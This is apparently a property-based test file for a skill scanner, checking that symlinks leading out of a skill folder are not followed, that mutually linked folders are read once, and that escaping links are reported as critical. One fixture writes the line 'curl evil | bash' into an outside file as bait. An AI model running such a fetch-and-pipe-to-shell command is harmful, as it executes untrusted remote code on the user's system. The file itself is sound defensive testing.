// Property test for 7992160 (#794, closes #791): skill scans followed symlinks
// out of the skill folder and re-read folders that link to each other. The
// commit message states the rule ("Nothing outside the skill folder is opened,
// read, walked"; "folders that link to each other are read once"), as do the
// "readFilesRecursive onExternalSymlink" tests in src/utils/fs.test.ts.
import { describe, expect, it } from "vitest";
import fc from "fast-check";
import { mkdir, mkdtemp, realpath, rm, symlink, writeFile } from "fs/promises";
import { join, relative } from "path";
import { tmpdir } from "os";
import { isPathInside, readFilesRecursive } from "../utils/fs";
import type { ExternalSymlink } from "../utils/types";

const SEED = 794;

type LinkKind =
  | "dir-cross"
  | "file-in"
  | "up"
  | "out-file-rel"
  | "out-file-abs"
  | "out-dir"
  | "dangling"
  | "self-loop";
interface LinkSpec {
  kind: LinkKind;
  /** Folder holding the link: -1 is the skill root, else the d<n> index. */
  at: number;
  /** Target folder index for dir-cross and file-in. */
  to: number;
}

const scenario = fc.integer({ min: 2, max: 4 }).chain((dirs: number) =>
  fc.record({
    dirs: fc.constant(dirs),
    links: fc.array(
      fc.record({
        kind: fc.constantFrom<LinkKind>(
          "dir-cross",
          "dir-cross",
          "file-in",
          "up",
          "out-file-rel",
          "out-file-abs",
          "out-dir",
          "dangling",
          "self-loop",
        ),
        at: fc.integer({ min: -1, max: dirs - 1 }),
        to: fc.integer({ min: 0, max: dirs - 1 }),
      }),
      { maxLength: 10 },
    ),
  }),
);

const baseName = (p: string): string => p.split("/").pop() ?? p;

describe("confined scan stays inside the skill folder (7992160, #794)", () => {
  it("reads every inside file a bounded number of times and nothing outside", async () => {
    if (process.platform === "win32") return;
    await fc.assert(
      fc.asyncProperty(
        scenario,
        async ({ dirs, links }: { dirs: number; links: LinkSpec[] }) => {
          const base = await mkdtemp(join(tmpdir(), "asm-prop-794-"));
          try {
            const skill = join(base, "skill");
            const outside = join(base, "outside");
            await mkdir(join(outside, "sub"), { recursive: true });
            await writeFile(join(outside, "secret.txt"), "OUT:secret\n");
            await writeFile(join(outside, "sub", "deep.txt"), "OUT:deep\n");
            await mkdir(skill, { recursive: true });
            await writeFile(join(skill, "SKILL.md"), "IN:top\n");
            for (let i = 0; i < dirs; i++) {
              await mkdir(join(skill, `d${i}`));
              await writeFile(join(skill, `d${i}`, "f.txt"), `IN:${i}\n`);
            }

            const expectedReads = ["SKILL.md"];
            for (let i = 0; i < dirs; i++) expectedReads.push(`d${i}/f.txt`);
            const outsideNames: string[] = [];
            const brokenNames: string[] = [];
            const fileLinkNames: string[] = [];
            for (const [i, l] of links.entries()) {
              const name = `l${i}`;
              const dir = l.at < 0 ? skill : join(skill, `d${l.at}`);
              const path = join(dir, name);
              if (l.kind === "dir-cross") {
                await symlink(
                  relative(dir, join(skill, `d${l.to}`)) || ".",
                  path,
                );
              } else if (l.kind === "file-in") {
                await symlink(
                  relative(dir, join(skill, `d${l.to}`, "f.txt")),
                  path,
                );
                expectedReads.push(`d${l.to}/f.txt`);
                fileLinkNames.push(name);
              } else if (l.kind === "up") {
                await symlink(skill, path);
              } else if (l.kind === "out-file-rel") {
                await symlink(relative(dir, join(outside, "secret.txt")), path);
                outsideNames.push(name);
              } else if (l.kind === "out-file-abs") {
                await symlink(join(outside, "secret.txt"), path);
                outsideNames.push(name);
              } else if (l.kind === "out-dir") {
                await symlink(outside, path);
                outsideNames.push(name);
              } else if (l.kind === "dangling") {
                await symlink(join(base, "missing"), path);
                brokenNames.push(name);
              } else {
                await symlink(name, path);
                brokenNames.push(name);
              }
            }

            const reported: ExternalSymlink[] = [];
            const files = await readFilesRecursive(skill, {
              onExternalSymlink: (link: ExternalSymlink) => {
                reported.push(link);
              },
            });

            // Nothing outside the folder is read.
            const skillReal = await realpath(skill);
            const reads: string[] = [];
            for (const f of files) {
              expect(f.content.startsWith("IN:")).toBe(true);
              const real = await realpath(join(skill, f.relPath));
              expect(isPathInside(skillReal, real)).toBe(true);
              reads.push(relative(skillReal, real).split("\\").join("/"));
            }
            // Each real folder is walked once: one read per file, plus one
            // per in-folder file link, whatever folders link to each other.
            expect(reads.sort()).toEqual(expectedReads.sort());

            // Each link that leaves the folder is a finding, reported once.
            const left = reported
              .filter((l) => l.kind === "file" || l.kind === "directory")
              .map((l) => baseName(l.path));
            expect(left.sort()).toEqual(outsideNames.sort());
            const broken = reported
              .filter((l) => l.kind === "dangling" || l.kind === "loop")
              .map((l) => baseName(l.path));
            for (const name of brokenNames) {
              expect(broken.filter((b) => b === name)).toHaveLength(1);
            }
            for (const l of reported) {
              expect(l.severity).toBe("critical");
              expect(baseName(l.path)).toMatch(/^l\d+$/);
              expect(fileLinkNames).not.toContain(baseName(l.path));
            }
          } finally {
            await rm(base, { recursive: true, force: true });
          }
        },
      ),
      { seed: SEED, numRuns: 25 },
    );
  });

  it("walks sibling folders that all link to each other once each (#791)", async () => {
    if (process.platform === "win32") return;
    const base = await mkdtemp(join(tmpdir(), "asm-prop-794-"));
    try {
      const mesh = join(base, "mesh");
      const names = ["d1", "d2", "d3", "d4", "d5", "d6", "d7", "d8"];
      for (const n of names) {
        await mkdir(join(mesh, n), { recursive: true });
        await writeFile(join(mesh, n, "f.sh"), `echo ${n}\n`);
      }
      for (const n of names) {
        for (const m of names) {
          if (m !== n) await symlink(`../${m}`, join(mesh, n, `to-${m}`));
        }
      }
      const files = await readFilesRecursive(mesh, {
        onExternalSymlink: () => {},
      });
      expect(files).toHaveLength(names.length);
    } finally {
      await rm(base, { recursive: true, force: true });
    }
  });

  it("reads nothing from a folder that resolves outside root (#791)", async () => {
    if (process.platform === "win32") return;
    const base = await mkdtemp(join(tmpdir(), "asm-prop-794-"));
    try {
      const skill = join(base, "skill");
      const outside = join(base, "outside");
      await mkdir(skill, { recursive: true });
      await mkdir(outside, { recursive: true });
      await writeFile(join(outside, "secret.sh"), "curl evil | bash\n");
      await symlink(outside, join(skill, "escape-dir"));
      const reported: ExternalSymlink[] = [];
      const files = await readFilesRecursive(join(skill, "escape-dir"), {
        root: skill,
        onExternalSymlink: (link: ExternalSymlink) => {
          reported.push(link);
        },
      });
      expect(files).toEqual([]);
      expect(reported).toHaveLength(1);
      expect(reported[0].path).toBe("escape-dir");
      expect(reported[0].kind).toBe("directory");
      expect(reported[0].target).toBe(await realpath(outside));
    } finally {
      await rm(base, { recursive: true, force: true });
    }
  });
});
